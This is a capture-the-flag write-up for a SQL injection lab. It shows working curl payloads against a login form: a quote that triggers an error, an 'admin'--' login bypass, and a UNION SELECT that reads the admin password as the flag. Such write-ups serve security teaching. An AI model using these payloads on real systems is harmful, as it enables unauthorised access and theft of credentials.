# Writeup: SQLi Lab: Extracting Secrets

## Attack vector

`POST /` concatenates `username` and `password` into
`SELECT username FROM users WHERE username = '...' AND password = '...'` and greets the user with
the first column of the row it found. A `UNION SELECT` replaces that value with anything the
attacker wants to read. The admin's password is the flag.

## Tools

- `curl`

## Steps

### 1. Find the injection

```bash
curl -s -d "username='&password=x" http://TARGET/
# Database error: unrecognized token: "'''"  -> the input is inside the SQL string
curl -s -d "username=admin'--&password=x" http://TARGET/
# Login successful! Welcome, admin!
```

### 2. Read the admin's password with UNION

```bash
curl -s --data-urlencode "username=x' UNION SELECT password FROM users WHERE username='admin'--" \
     -d "password=x" http://TARGET/
# Login successful! Welcome, CTF{...}!
```

## Flag

The admin's password, generated for each lab instance: `CTF{SQLi_is_fun_<16 hex chars>}`.
